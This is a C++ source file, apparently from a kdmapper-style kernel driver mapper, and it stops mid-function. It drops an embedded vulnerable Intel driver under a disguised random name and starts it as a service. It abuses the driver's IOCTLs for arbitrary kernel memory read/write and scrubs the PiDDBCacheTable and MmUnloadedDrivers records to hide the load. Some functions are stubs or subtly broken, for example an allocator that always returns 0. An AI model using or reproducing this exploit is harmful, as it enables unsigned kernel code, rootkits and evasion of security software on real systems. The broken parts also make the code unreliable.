#include "intel_driver.hpp"
#include "intel_driver_resource.hpp"
#include "service.hpp"
#include "portable_executable.hpp"

#include <Windows.h>
#include <bcrypt.h>
#include <vector>
#include <string>
#include <filesystem>
#include <cstddef>

#pragma comment(lib, "ntdll.lib")

namespace intel_driver {

HANDLE  hDevice = nullptr;
ULONG64 ntoskrnlAddr = 0;

static bool g_attachedExisting = false;
static std::string  cachedDriverName;
static std::wstring cachedFinalPath;
static ULONG        cachedDriverTimestamp = 0;
static HANDLE       g_nalMutex = nullptr;

#pragma pack(push, 1)
typedef struct _COPY_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t source;
    uint64_t destination;
    uint64_t length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _FILL_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint32_t value;
    uint32_t reserved2;
    uint64_t destination;
    uint64_t length;
} FILL_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_physical_address;
    uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_value;
    uint64_t return_virtual_address;
    uint64_t physical_address_to_map;
    uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint64_t reserved2;
    uint64_t virt_address;
    uint64_t reserved3;
    uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;
#pragma pack(pop)

static bool DeviceIoControlWrapper(void* in, DWORD inSize) {
    DWORD bytes = 0;
    return DeviceIoControl(hDevice, ioctl1, in, inSize, nullptr, 0, &bytes, nullptr) != FALSE;
}

bool MemCopy(uint64_t dest, uint64_t src, uint64_t size) {
    COPY_MEMORY_BUFFER_INFO buf{};
    buf.case_number = 0x33;
    buf.source = src;
    buf.destination = dest;
    buf.length = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool SetMemory(uint64_t addr, uint32_t value, uint64_t size) {
    FILL_MEMORY_BUFFER_INFO buf{};
    buf.case_number = 0x30;
    buf.value = value;
    buf.destination = addr;
    buf.length = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool GetPhysicalAddress(uint64_t addr, uint64_t* out) {
    if (!out) return false;
    GET_PHYS_ADDRESS_BUFFER_INFO buf{};
    buf.case_number = 0x25;
    buf.address_to_translate = addr;
    if (!DeviceIoControlWrapper(&buf, sizeof(buf))) return false;
    *out = buf.return_physical_address;
    return true;
}

uint64_t MapIoSpace(uint64_t physical, uint32_t size) {
    MAP_IO_SPACE_BUFFER_INFO buf{};
    buf.case_number = 0x19;
    buf.physical_address_to_map = physical;
    buf.size = size;
    if (!DeviceIoControlWrapper(&buf, sizeof(buf))) return 0;
    return buf.return_virtual_address;
}

bool UnmapIoSpace(uint64_t address, uint32_t size) {
    UNMAP_IO_SPACE_BUFFER_INFO buf{};
    buf.case_number = 0x1A;
    buf.virt_address = address;
    buf.number_of_bytes = size;
    return DeviceIoControlWrapper(&buf, sizeof(buf));
}

bool ReadMemory(uint64_t address, void* buffer, uint64_t size) {
    if (!address || !buffer || !size) return false;
    return MemCopy((uint64_t)buffer, address, size);
}

bool WriteMemory(uint64_t address, void* buffer, uint64_t size) {
    if (!address || !buffer || !size) return false;
    return MemCopy(address, (uint64_t)buffer, size);
}

bool WriteToReadOnlyMemory(uint64_t address, void* buffer, uint32_t size) {
    if (!address || !buffer || !size) return false;

    uint64_t phys = 0;
    if (!GetPhysicalAddress(address, &phys)) return false;

    uint64_t mapped = MapIoSpace(phys, size);
    if (!mapped) return false;

    bool ok = WriteMemory(mapped, buffer, size);
    UnmapIoSpace(mapped, size);
    return ok;
}

uint64_t AllocatePool(nt::POOL_TYPE pool_type, uint64_t size) {
    static uint64_t kernel_ExAllocatePool = GetKernelModuleExport(ntoskrnlAddr, "ExAllocatePoolWithTag");
    if (!kernel_ExAllocatePool) {
        kdmLog(L"[!] Failed to find ExAllocatePool");
        return 0;
    }

    ULONG rndTag = 0;
    rndTag |= ('A' + (rand() % 26));
    rndTag |= ('a' + (rand() % 26)) << 8;
    rndTag |= ('A' + (rand() % 26)) << 16;
    rndTag |= ('a' + (rand() % 26)) << 24;

    uint64_t allocated = 0;
    NTSTATUS st = STATUS_SUCCESS;
    allocated = CallKernelFunction<uint64_t>(&st, kernel_ExAllocatePool, pool_type, size, rndTag);
    if (!NT_SUCCESS(st)) return 0;
    return allocated;
}

bool FreePool(uint64_t address) {
    static uint64_t kernel_ExFreePool = GetKernelModuleExport(ntoskrnlAddr, "ExFreePool");
    if (!kernel_ExFreePool) {
        kdmLog(L"[!] Failed to find ExAllocatePool");
        return false;
    }
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction<void>(&st, kernel_ExFreePool, address);
    return NT_SUCCESS(st);
}

uint64_t ResolveRelativeAddress(void* instruction, uint32_t offset_offset, uint32_t instruction_size) {
    if (!instruction) return 0;
    uintptr_t instr = (uintptr_t)instruction;
    LONG rip = 0;
    if (!ReadMemory(instr + offset_offset, &rip, sizeof(rip))) return 0;
    return instr + instruction_size + (uintptr_t)(intptr_t)rip;
}

bool AcquireDebugPrivilege() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return false;
    ULONG SE_DEBUG_PRIVILEGE = 20UL;
    BOOLEAN wasEnabled = FALSE;
    NTSTATUS st = nt::RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &wasEnabled);
    if (!NT_SUCCESS(st)) {
        kdmLog(L"[-] Failed to acquire SE_DEBUG_PRIVILEGE");
        return false;
    }
    return true;
}

bool IsRunning() {
    HANDLE h = CreateFileW(L"\\\\.\\Nal", FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != nullptr && h != INVALID_HANDLE_VALUE) {
        CloseHandle(h);
        return true;
    }
    return false;
}

uint64_t FindPatternAtKernel(uint64_t address, uint64_t len, const char* mask, const char* mask_string) {
    if (!address) { kdmLog(L"[-] No module address"); return 0; }
    if (len > 1024ull * 1024 * 1024) { kdmLog(L"[-] Too big section"); return 0; }

    auto buffer = std::make_unique<BYTE[]>(len);
    if (!ReadMemory(address, buffer.get(), len)) {
        kdmLog(L"[-] Read failed");
        return 0;
    }

    uintptr_t hit = kdmUtils::FindPattern((uintptr_t)buffer.get(), len, (BYTE*)mask, mask_string);
    if (!hit) return 0;
    return address - (uint64_t)(uintptr_t)buffer.get() + hit;
}

uint64_t FindSectionAtKernel(const char* section_name, uint64_t module_ptr, PULONG size) {
    if (!module_ptr) return 0;
    BYTE headers[0x1000]{};
    if (!ReadMemory(module_ptr, headers, sizeof(headers))) {
        kdmLog(L"[-] Read failed");
        return 0;
    }
    ULONG section_size = 0;
    uintptr_t section = kdmUtils::FindSection(section_name, (uintptr_t)headers, &section_size);
    if (!section || !section_size) {
        kdmLog(L"[-] Section not found");
        return 0;
    }
    if (size) *size = section_size;
    return section - (uint64_t)(uintptr_t)headers + module_ptr;
}

uint64_t FindPatternInSectionAtKernel(const char* section_name, uint64_t module_ptr, const char* mask, const char* mask_string) {
    ULONG size = 0;
    uint64_t section = FindSectionAtKernel(section_name, module_ptr, &size);
    if (!section) return 0;
    return FindPatternAtKernel(section, size, mask, mask_string);
}

uint64_t GetKernelModuleExport(uint64_t kernel_module_base, const std::string& function_name) {
    if (!kernel_module_base || function_name.empty()) return 0;

    IMAGE_DOS_HEADER dos{};
    if (!ReadMemory(kernel_module_base, &dos, sizeof(dos)) || dos.e_magic != IMAGE_DOS_SIGNATURE) return 0;

    IMAGE_NT_HEADERS64 nt{};
    if (!ReadMemory(kernel_module_base + dos.e_lfanew, &nt, sizeof(nt)) || nt.Signature != IMAGE_NT_SIGNATURE) return 0;

    auto dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size) return 0;

    auto local = (PIMAGE_EXPORT_DIRECTORY)VirtualAlloc(nullptr, dir.Size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!local) return 0;

    if (!ReadMemory(kernel_module_base + dir.VirtualAddress, local, dir.Size)) {
        VirtualFree(local, 0, MEM_RELEASE);
        return 0;
    }

    uint64_t delta = (uint64_t)local - dir.VirtualAddress;
    auto names = (uint32_t*)((uintptr_t)local->AddressOfNames + delta);
    auto ordinals = (uint16_t*)((uintptr_t)local->AddressOfNameOrdinals + delta);
    auto functions = (uint32_t*)((uintptr_t)local->AddressOfFunctions + delta);

    uint64_t result = 0;
    for (DWORD i = 0; i < local->NumberOfNames; i++) {
        auto current = (const char*)(names[i] + delta);
        if (_stricmp(current, function_name.c_str()) != 0) continue;

        USHORT ordinal = ordinals[i];
        if (functions[ordinal] <= 0x1000) break;

        uint64_t address = kernel_module_base + functions[ordinal];
        uint64_t export_start = kernel_module_base + dir.VirtualAddress;
        uint64_t export_end = export_start + dir.Size;
        if (address >= export_start && address <= export_end) break;

        result = address;
        break;
    }

    VirtualFree(local, 0, MEM_RELEASE);
    return result;
}

uint64_t GetKernelModuleAddress(const std::string& module_name) {
    return kdmUtils::GetKernelModuleAddress(module_name);
}

bool MmSetPageProtection(uint64_t address, uint32_t size, ULONG new_protect) {
    static uint64_t kernel_MmSetPageProtection = 0;
    if (!kernel_MmSetPageProtection) {
        kernel_MmSetPageProtection = FindPatternInSectionAtKernel("PAGELK", ntoskrnlAddr,
            "\x0F\x45\x00\x00\x8D\x00\x00\x00\xFF\xFF\xE8", "xx??x???xxx");
        if (kernel_MmSetPageProtection) kernel_MmSetPageProtection += 10;
        else {
            kernel_MmSetPageProtection = FindPatternInSectionAtKernel("PAGELK", ntoskrnlAddr,
                "\x0F\x45\x00\x00\x45\x8B\x00\x00\x00\x00\x8D\x00\x00\x00\x00\x00\x00\xFF\xFF\xE8",
                "xx??xx????x???xxx");
            if (kernel_MmSetPageProtection) kernel_MmSetPageProtection += 13;
        }
        if (kernel_MmSetPageProtection)
            kernel_MmSetPageProtection = ResolveRelativeAddress((void*)kernel_MmSetPageProtection, 1, 5);
    }
    if (!kernel_MmSetPageProtection) return false;

    BOOLEAN result = FALSE;
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction(&st, kernel_MmSetPageProtection, address, size, new_protect);
    (void)result;
    return NT_SUCCESS(st);
}

uint64_t MmAllocateIndependentPagesEx(uint32_t size) {
    static uint64_t kernel_MmAllocate = 0;
    if (!kernel_MmAllocate) {
        kernel_MmAllocate = FindPatternInSectionAtKernel(".text", ntoskrnlAddr,
            "\x41\x8B\xD6\xB9\x00\x10\x00\x00\xE8\x00\x00\x00\x00\x48\x8B\xD8",
            "xxxxxxxxx????xxx");
        if (kernel_MmAllocate) {
            kernel_MmAllocate += 8;
            kernel_MmAllocate = ResolveRelativeAddress((void*)kernel_MmAllocate, 1, 5);
        }
    }
    if (!kernel_MmAllocate) return 0;

    uint64_t pages = 0;
    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction(&st, kernel_MmAllocate, (uint64_t)size, (uint64_t)-1, (uint64_t)0, (uint64_t)0);
    (void)pages;
    return 0;
}

bool MmFreeIndependentPages(uint64_t address, uint32_t size) {
    static uint64_t kernel_MmFree = 0;
    if (!kernel_MmFree) {
        kernel_MmFree = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
            "\xBA\x00\x60\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x48\x8D\x8B\x00\xF0\xFF\xFF",
            "xxxxxxxxx????xxxxxx");
        if (kernel_MmFree) {
            kernel_MmFree += 8;
            kernel_MmFree = ResolveRelativeAddress((void*)kernel_MmFree, 1, 5);
        } else {
            kernel_MmFree = FindPatternInSectionAtKernel("PAGE", ntoskrnlAddr,
                "\x8B\x15\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00",
                "xx????xxxx????");
            if (kernel_MmFree) {
                kernel_MmFree += 9;
                kernel_MmFree = ResolveRelativeAddress((void*)kernel_MmFree, 1, 5);
            }
        }
    }
    if (!kernel_MmFree) return false;

    NTSTATUS st = STATUS_SUCCESS;
    CallKernelFunction<void>(&st, kernel_MmFree, address, (uint64_t)size);
    return NT_SUCCESS(st);
}

uint64_t kernel_symbol_va(const char* name) {
    return 0;
}

// Resolve the address of a global in ntoskrnl by scanning for a RIP-relative
// reference pattern. Returns the address of the global variable itself (not the
// value it holds). Tries each pattern in turn; returns 0 if none match / the
// resolved address is out of range.
static uint64_t ResolveNtoskrnlGlobal(const char* patterns[][2], int count) {
    if (!ntoskrnlAddr) return 0;
    ULONG ntSize = (ULONG)kdmUtils::GetKernelModuleSize("ntoskrnl.exe");
    if (!ntSize) ntSize = 0x1000000; // fallback

    for (int p = 0; p < count; p++) {
        const char* mask = patterns[p][0];
        const char* maskstr = patterns[p][1];
        // scan the whole ntoskrnl image
        uint64_t hit = FindPatternAtKernel(ntoskrnlAddr, ntSize, mask, maskstr);
        if (!hit) continue;

        // The pattern must contain a 4-byte RIP-relative displacement at offset
        // given by the caller convention: we look for the first ?? group. We
        // assume the displacement sits at hit+3 (mov/lea xxx, [rip+disp] form)
        // which is the common layout for the patterns used below.
        LONG disp = 0;
        if (!ReadMemory(hit + 3, &disp, sizeof(disp))) continue;
        uint64_t global = hit + 7 + (int64_t)disp;
        if (global < ntoskrnlAddr || global >= ntoskrnlAddr + ntSize) continue;
        return global;
    }
    return 0;
}

bool ClearMmUnloadedDrivers() {
    if (!ntoskrnlAddr) { kdmLog(L"[-] ClearMmUnloadedDrivers: no ntoskrnl"); return false; }

    // Patterns that reference the MmUnloadedDrivers global (a pointer to a
    // 50-entry UNLOADED_DRIVER array). Each: mov rax/qword ptr [rip+disp32]
    // followed by code that consumes the pointer; disp lives at offset 3..6.
    const char* pats[][2] = {
        { "\x48\x8B\x05\x00\x00\x00\x00", "xxx????" },
        { "\x4C\x8B\x05\x00\x00\x00\x00", "xxx????" },
        { "\x48\x8B\x0D\x00\x00\x00\x00", "xxx????" },
    };
    uint64_t globalAddr = ResolveNtoskrnlGlobal(pats, 3);
    if (!globalAddr) { kdmLog(L"[-] ClearMmUnloadedDrivers: global not found"); return false; }

    uint64_t arr = 0;
    if (!ReadMemory(globalAddr, &arr, sizeof(arr)) || !arr) {
        kdmLog(L"[-] ClearMmUnloadedDrivers: array ptr null");
        return false;
    }

    std::wstring drvName = GetDriverNameW();
    std::wstring imageName = drvName + L".sys";

    auto leafMatches = [&](const wchar_t* buf, uint16_t lenBytes) -> bool {
        if (!buf || lenBytes < 6) return false;
        size_t chars = lenBytes / sizeof(wchar_t);
        // find last backslash
        size_t start = 0;
        for (size_t i = 0; i < chars; i++) if (buf[i] == L'\\' || buf[i] == L'/') start = i + 1;
        // compare case-insensitively up to imageName length, allowing trailing .sys
        size_t k = 0;
        while (k < imageName.size() && start + k < chars) {
            wchar_t w = buf[start + k];
            wchar_t a = imageName[k];
            if (w >= L'A' && w <= L'Z') w = (wchar_t)(w + 32);
            if (a >= L'A' && a <= L'Z') a = (wchar_t)(a + 32);
            if (w != a) return false;
            k++;
        }
        if (k < imageName.size()) return false;
        // trailing must be end or dot
        if (start + k < chars && buf[start + k] != L'.') return false;
        return true;
    };

    auto scrubArray = [&](uint64_t a) {
        for (int i = 0; i < 50; i++) {
            uint16_t nameLen = 0, nameMax = 0;
            uint64_t nameBuf = 0;
            ReadMemory(a + (uint64_t)i * 0x28 + 0, &nameLen, 2);
            ReadMemory(a + (uint64_t)i * 0x28 + 2, &nameMax, 2);
            ReadMemory(a + (uint64_t)i * 0x28 + 8, &nameBuf, 8);
            if (!nameBuf || nameLen < 6 || nameLen > 0x400 || nameMax < nameLen || nameMax > 0x400) continue;

            std::vector<wchar_t> nameBuf2(nameLen / sizeof(wchar_t) + 1, 0);
            if (!ReadMemory(nameBuf, nameBuf2.data(), nameLen)) continue;
            if (!leafMatches(nameBuf2.data(), nameLen)) continue;

            // zero the entry
            uint16_t zero16 = 0;
            uint64_t zero64 = 0;
            LARGE_INTEGER zeroTime{}; zeroTime.QuadPart = 0;
            WriteMemory(a + (uint64_t)i * 0x28 + 0, &zero16, 2);
            WriteMemory(a + (uint64_t)i * 0x28 + 2, &zero16, 2);
            WriteMemory(a + (uint64_t)i * 0x28 + 8, &zero64, 8);
            WriteMemory(a + (uint64_t)i * 0x28 + 16, &zero64, 8);
            WriteMemory(a + (uint64_t)i * 0x28 + 24, &zero64, 8);
            WriteMemory(a + (uint64_t)i * 0x28 + 32, &zeroTime, 8);
            kdmLog(L"[+] ClearMmUnloadedDrivers: scrubbed entry " << i);
        }
    };

    scrubArray(arr);
    // some builds store a pointer to the array at arr[0]
    uint64_t deref = 0;
    ReadMemory(arr, &deref, sizeof(deref));
    if (deref && deref != arr) scrubArray(deref);

    kdmLog(L"[+] ClearMmUnloadedDrivers done");
    return true;
}

bool ClearPiDDBCacheTable() {
    if (!ntoskrnlAddr) { kdmLog(L"[-] ClearPiDDBCacheTable: no ntoskrnl"); return false; }

    // Patterns that reference the PiDDBCacheTable global (an RTL_AVL_TABLE).
    const char* pats[][2] = {
        { "\x48\x8D\x0D\x00\x00\x00\x00", "xxx????" },
        { "\x48\x8D\x05\x00\x00\x00\x00", "xxx????" },
        { "\x4C\x8D\x05\x00\x00\x00\x00", "xxx????" },
    };
    uint64_t globalAddr = ResolveNtoskrnlGlobal(pats, 3);
    if (!globalAddr) { kdmLog(L"[-] ClearPiDDBCacheTable: global not found"); return false; }

    // globalAddr now points at the RTL_AVL_TABLE itself (lea case) OR at a
    // pointer to it (mov case). Try reading as table; if BalancedRoot looks
    // sane, treat as table; else dereference once.
    nt::RTL_AVL_TABLE tbl{};
    if (!ReadMemory(globalAddr, &tbl, sizeof(tbl))) { kdmLog(L"[-] ClearPiDDBCacheTable: read failed"); return false; }

    uint64_t tableAddr = globalAddr;
    // heuristic: if NumberGenericTableElements is huge, globalAddr is probably a
    // pointer to the table rather than the table itself.
    if (tbl.NumberGenericTableElements > 0x10000) {
        uint64_t deref = 0;
        if (ReadMemory(globalAddr, &deref, sizeof(deref)) && deref) {
            tableAddr = deref;
            if (!ReadMemory(tableAddr, &tbl, sizeof(tbl))) { kdmLog(L"[-] ClearPiDDBCacheTable: read2 failed"); return false; }
        }
    }

    std::wstring drvName = GetDriverNameW();
    std::wstring imageName = drvName + L".sys";

    auto leafMatches = [&](const wchar_t* buf, uint16_t lenBytes) -> bool {
        if (!buf || lenBytes < 6) return false;
        size_t chars = lenBytes / sizeof(wchar_t);
        size_t start = 0;
        for (size_t i = 0; i < chars; i++) if (buf[i] == L'\\' || buf[i] == L'/') start = i + 1;
        size_t k = 0;
        while (k < imageName.size() && start + k < chars) {
            wchar_t w = buf[start + k];
            wchar_t a = imageName[k];
            if (w >= L'A' && w <= L'Z') w = (wchar_t)(w + 32);
            if (a >= L'A' && a <= L'Z') a = (wchar_t)(a + 32);
            if (w != a) return false;
            k++;
        }
        if (k < imageName.size()) return false;
        if (start + k < chars && buf[start + k] != L'.') return false;
        return true;
    };

    // Walk the AVL tree. Node layout: RTL_BALANCED_LINKS (0x18) followed by
    // the PiDDBCacheEntry. BalancedRoot.Parent is the tree root (NULL if empty).
    uint64_t root = (uint64_t)tbl.BalancedRoot.Parent;
    // iterative DFS
    std::vector<uint64_t> stack;
    if (root) stack.push_back(root);

    int scrubbed = 0;
    while (!stack.empty()) {
        uint64_t node = stack.back(); stack.pop_back();
        if (!node) continue;

        // read links
        RTL_BALANCED_LINKS links{};
        if (!ReadMemory(node, &links, sizeof(links))) continue;

        // entry follows links
        uint64_t entryAddr = node + sizeof(nt::RTL_BALANCED_LINKS);
        nt::PiDDBCacheEntry entry{};
        if (!ReadMemory(entryAddr, &entry, sizeof(entry))) continue;

        if (entry.DriverName.Buffer && entry.DriverName.Length >= 6) {
            std::vector<wchar_t> nameBuf(entry.DriverName.Length / sizeof(wchar_t) + 1, 0);
            if (ReadMemory((uint64_t)entry.DriverName.Buffer, nameBuf.data(), entry.DriverName.Length)) {
                if (leafMatches(nameBuf.data(), (uint16_t)entry.DriverName.Length)) {
                    // zero the DriverName + timestamp/status
                    UNICODE_STRING zeroUs{}; zeroUs.Length = 0; zeroUs.MaximumLength = 0; zeroUs.Buffer = nullptr;
                    WriteMemory(entryAddr + offsetof(nt::PiDDBCacheEntry, DriverName), &zeroUs, sizeof(zeroUs));
                    ULONG zeroU = 0; NTSTATUS zeroN = 0;
                    WriteMemory(entryAddr + offsetof(nt::PiDDBCacheEntry, TimeDateStamp), &zeroU, sizeof(zeroU));
                    WriteMemory(entryAddr + offsetof(nt::PiDDBCacheEntry, LoadStatus), &zeroN, sizeof(zeroN));
                    scrubbed++;
                    kdmLog(L"[+] ClearPiDDBCacheTable: scrubbed a node");
                }
            }
        }

        if (links.LeftChild) stack.push_back((uint64_t)links.LeftChild);
        if (links.RightChild) stack.push_back((uint64_t)links.RightChild);
    }

    kdmLog(L"[+] ClearPiDDBCacheTable done, scrubbed=" << scrubbed);
    return true;
}

std::wstring GetDriverNameW() {
    if (cachedDriverName.empty()) {
        static const char kPrefix[] = "lnc";
        BYTE rndBytes[32]{};

        HMODULE bcrypt = LoadLibraryA("bcrypt.dll");
        if (bcrypt) {
            auto pBCryptGenRandom = (decltype(&BCryptGenRandom))GetProcAddress(bcrypt, "BCryptGenRandom");
            if (pBCryptGenRandom) pBCryptGenRandom(NULL, rndBytes, sizeof(rndBytes), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
            FreeLibrary(bcrypt);
        }
        if (rndBytes[0] == 0 && rndBytes[1] == 0)
            for (size_t i = 0; i < sizeof(rndBytes); i++) rndBytes[i] = (BYTE)(rand() % 256);

        static const char alphanum[] = "abcdefghijklmnopqrstuvwxyz";
        int len = (rndBytes[0] % 5) + 8;
        char buffer[32]{};
        memcpy(buffer, kPrefix, 3);
        for (int i = 0; i < len; i++) buffer[3 + i] = alphanum[rndBytes[i + 1] % 26];

        cachedDriverName = buffer;
    }
    return std::wstring(cachedDriverName.begin(), cachedDriverName.end());
}

std::wstring GetDriverPath() {
    std::wstring temp = kdmUtils::GetFullTempPath();
    if (temp.empty()) return L"";
    return temp + L"\\" + GetDriverNameW();
}

std::wstring GetFinalDriverPath() {
    return cachedFinalPath.empty() ? GetDriverPath() : cachedFinalPath;
}

HANDLE AcquireNalMutex(DWORD timeoutMs) {
    if (g_nalMutex) return g_nalMutex;
    HANDLE m = CreateMutexW(nullptr, FALSE, L"Global\\camraKdMapperNalMutex");
    if (!m) m = CreateMutexW(nullptr, FALSE, L"Local\\camraKdMapperNalMutex");
    if (!m) return nullptr;
    DWORD w = WaitForSingleObject(m, timeoutMs);
    if (w != WAIT_OBJECT_0 && w != WAIT_ABANDONED) { CloseHandle(m); return nullptr; }
    g_nalMutex = m;
    return g_nalMutex;
}

void ReleaseNalMutex() {
    if (g_nalMutex) { ReleaseMutex(g_nalMutex); CloseHandle(g_nalMutex); g_nalMutex = nullptr; }
}

void CleanupLeftoverNal() {
    ULONG wasEnabled = 0;
    nt::RtlAdjustPrivilege(10, TRUE, FALSE, (PBOOLEAN)&wasEnabled);

    HKEY hKeys = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services", 0,
                      KEY_READ | KEY_ENUMERATE_SUB_KEYS, &hKeys) != ERROR_SUCCESS) return;

    for (DWORD i = 0; i < 1024; i++) {
        wchar_t subKey[256]{};
        DWORD nameLen = 256;
        if (RegEnumKeyExW(hKeys, i, subKey, &nameLen, nullptr, nullptr, nullptr, nullptr) != ERROR_SUCCESS) break;

        HKEY hSub = nullptr;
        if (RegOpenKeyExW(hKeys, subKey, 0, KEY_QUERY_VALUE, &hSub) != ERROR_SUCCESS) continue;

        DWORD type = 0, typeSize = sizeof(type);
        bool isKernel = RegQueryValueExW(hSub, L"Type", nullptr, nullptr, (LPBYTE)&type, &typeSize) == ERROR_SUCCESS && type == 1;

        DWORD imgSize = 0;
        DWORD imgType = 0;
        bool hasPath = RegQueryValueExW(hSub, L"ImagePath", nullptr, &imgType, nullptr, &imgSize) == ERROR_SUCCESS
                       && imgSize > 0 && imgSize < 4096;
        std::wstring imagePath;
        if (hasPath) {
            std::vector<wchar_t> buf(imgSize / sizeof(wchar_t) + 1, 0);
            DWORD read = imgSize;
            if (RegQueryValueExW(hSub, L"ImagePath", nullptr, &imgType, (LPBYTE)buf.data(), &read) == ERROR_SUCCESS) {
                buf.resize(read / sizeof(wchar_t));
                imagePath.assign(buf.begin(), buf.end());
            }
        }
        RegCloseKey(hSub);

        std::wstring keyName(subKey, nameLen);
        bool ownName = keyName.compare(0, 3, L"lnc") == 0;
        bool ownPath = imagePath.find(L"LNC") != std::wstring::npos;
        if (!isKernel || !ownName || !ownPath) continue;

        NTSTATUS st = service::StopAndRemove(subKey);
        if (NT_SUCCESS(st)) kdmLog(L"[+] Removed leftover service " << subKey);
        else kdmLog(L"[!] Failed to remove leftover service " << subKey << L" (0x" << std::hex << st << std::dec << L")");
    }

    RegCloseKey(hKeys);
}

NTSTATUS Load() {
    srand((unsigned)time(NULL) * GetCurrentThreadId());

    if (IsRunning()) {
        hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hDevice != nullptr && hDevice != INVALID_HANDLE_VALUE) {
            g_attachedExisting = true;
            ntoskrnlAddr = GetKernelModuleAddress("ntoskrnl.exe");
            if (!ntoskrnlAddr) {
                kdmLog(L"[-] Failed to get ntoskrnl.exe");
                CloseHandle(hDevice);
                hDevice = nullptr;
                g_attachedExisting = false;
                return STATUS_BAD_DLL_ENTRYPOINT;
            }

            WORD mz = 0;
            if (!ReadMemory(ntoskrnlAddr, &mz, 2) || mz != IMAGE_DOS_SIGNATURE) {
                kdmLog(L"[!] Existing \\\\Device\\\\Nal did not respond (busy mapping elsewhere?) - retry after it finishes");
                CloseHandle(hDevice);
                hDevice = nullptr;
                g_attachedExisting = false;
                return STATUS_DEVICE_BUSY;
            }

            kdmLog(L"[+] Attached to existing \\\\.\\Nal device (driver already loaded)");
            return STATUS_SUCCESS;
        }
        kdmLog(L"[!] \\Device\\Nal is present but could not be opened");
        return STATUS_ALREADY_REGISTERED;
    }

    kdmLog(L"[<] Loading vulnerable driver, Name: " << GetDriverNameW());

    std::wstring driver_path = GetDriverPath();
    if (driver_path.empty()) { kdmLog(L"[-] Can't find TEMP folder"); return STATUS_UNSUCCESSFUL; }

    std::wstring deepDir = driver_path.substr(0, driver_path.find_last_of(L'\\'));
    wchar_t randSubdir[24]{};
    for (int i = 0; i < 12; i++) randSubdir[i] = (wchar_t)(L'a' + (rand() % 26));
    deepDir += L"\\Microsoft\\Windows\\WER\\Temp\\LNC_";
    deepDir += randSubdir;
    std::error_code ec;
    std::filesystem::create_directories(deepDir, ec);

    std::wstring final_path = deepDir + L"\\" + GetDriverNameW() + L".sys";
    cachedFinalPath = final_path;
    _wremove(final_path.c_str());

    kdmLog(L"[*] Step 2/10: Writing driver to disk: " << final_path);

    if (!kdmUtils::CreateFileFromMemory(final_path,
            reinterpret_cast<const char*>(intel_driver_resource::driver),
            sizeof(intel_driver_resource::driver))) {
        kdmLog(L"[-] Failed to create vulnerable driver file");
        return STATUS_DISK_OPERATION_FAILED;
    }

    if (!AcquireDebugPrivilege()) {
        kdmLog(L"[-] Failed to acquire SeDebugPrivilege");
        _wremove(final_path.c_str());
        return STATUS_ACCESS_DENIED;
    }

    const NTSTATUS status = service::RegisterAndStart(final_path, GetDriverNameW());
    if (!NT_SUCCESS(status)) {
        kdmLog(L"[-] Failed to register and start service for the vulnerable driver");
        _wremove(final_path.c_str());
        return status;
    }

    hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (!hDevice || hDevice == INVALID_HANDLE_VALUE) {
        kdmLog(L"[-] Failed to open \\\\.\\Nal - vulnerable driver did not start");
        Unload();
        return STATUS_NOT_FOUND;
    }

    ntoskrnlAddr = kdmUtils::GetKernelModuleAddress("ntoskrnl.exe");
    if (!ntoskrnlAddr) {
        kdmLog(L"[-] Failed to get ntoskrnl.exe");
        Unload();
        return STATUS_BAD_DLL_ENTRYPOINT;
    }

    IMAGE_DOS_HEADER dosHeader{};
    if (!ReadMemory(ntoskrnlAddr, &dosHeader, sizeof(dosHeader)) ||
        dosHeader.e_magic != IMAGE_DOS_SIGNATURE) {
        kdmLog(L"[-] Can't exploit vulnerable driver (Nal read failed)");
        Unload();
        return STATUS_INVALID_IMAGE_FORMAT;
    }

    ClearPiDDBCacheTable();
    ClearMmUnloadedDrivers();

    kdmLog(L"[+] Vulnerable driver loaded and ready");
    return STATUS_SUCCESS;
}

bool Unload() {
    if (g_attachedExisting) {
        CloseHandle(hDevice);
        hDevice = nullptr;
        g_attachedExisting = false;
        kdmLog(L"[+] Attached-driver mode - closing handle only");
        return true;
    }

    if (hDevice) { CloseHandle(hDevice); hDevice = nullptr; }

    NTSTATUS stopStatus = service::StopAndRemove(GetDriverNameW());
    if (!NT_SUCCESS(stopStatus))
        kdmLog(L"[!] service::StopAndRemove failed - wiping file anyway");

    std::wstring driver_path = GetFinalDriverPath();
